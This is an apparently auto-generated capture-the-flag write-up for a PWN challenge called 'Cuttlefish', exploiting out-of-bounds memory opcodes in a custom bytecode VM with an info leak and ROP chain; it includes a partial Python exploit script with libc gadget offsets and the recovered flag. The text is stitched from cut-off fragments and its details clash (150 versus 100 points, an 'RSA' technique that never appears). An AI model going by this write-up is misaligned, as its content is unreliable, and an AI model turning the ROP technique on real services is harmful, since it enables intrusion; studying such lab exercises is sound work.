# Cuttlefish

- **Team:** NotSoSad
- **Category:** PWN
- **Points:** 150
- **Difficulty:** Hard
- **Techniques:** RSA, Heap / ROP Pwn

## Objective
> A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering Points: 100 Author: `devjr` Provided Resources: - `cuttlefish-handout.tar.gz` (1.1 MB) — contained the VM binary and matching libc - Challenge service: `nc 20.207.193.56 9103`

## Triage & Recon
Analyzed provided PWN artifacts.

## Core Approach
#### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allows limited interaction via the VM's own `READ`/`PRINT` opcodes. The objective was to read `/flag.txt` on the remote host and exfiltrate its contents through the socket. #### Tools Used - Python 3 - `pwntools` - Custom VM bytecode assembler (`asm.py`, written for this challenge) - Custom exploit driver (`remote_exploit.py`, written for this challenge) #### Initial Observations Inspection of the VM binary from the handout showed two pairs of memory-access opcodes: - `LOAD` (`0x20`) / `STORE` (`0x21`) — operate on a memory inde

## Key Steps
1. Challenge Description: > A small virtual machine runs whatever program you feed it. Read the flag from `/flag.txt` on the server. > > `nc 20.207.193.56 9103` Category: Pwn / Reverse Engineering
2. Solution: #### Challenge Overview The challenge exposes a custom bytecode virtual machine over a TCP socket. The VM accepts an attacker-supplied program, executes it, and then allo

## Solve Script / Commands
```python
import sys, struct, time
sys.path.insert(0,'.')
from asm import *
from pwn import *

context.log_level = 'info'

POP_RDI     = 0x2a3e5
POP_RSI     = 0x2be51
POP_RDX_RBX = 0x90399
POP_RAX     = 0x45e40
SYSCALL_RET = 0x91206
XCHG_EDI_EAX = 0x164e3e

BIN_LEAK_IDX  = 38
LIBC_LEAK_IDX = 45
RETADDR_IDX   = 39

def build_program():
    prog = b''
    for idx in (BIN_LEAK_IDX, LIBC_LEAK_IDX):
        prog += LOAD_IMM(0, idx)
        prog += LOAD_IND(1, 0)
        prog += PRINT(1)
    n_slots = 44
    for i in range(n_slots):
        idx = RETADDR_IDX + i
        prog += LOAD_IMM(0, idx)
        prog += READ(1)
        prog += STORE_IND(0, 1)
    return prog, n_slots

def main():
    prog, n_slots = build_program()
    assert len(prog) <= 2048, len(prog)

# ... (truncated for brevity; see full script in repo)
```

## Verified Flag
```text
BYPASS_CTF{ink_vm_r4w_curs0r_oob_st4ck_r0p_f93cff54}
```

## Takeaway
Verified flag extraction for Cuttlefish.
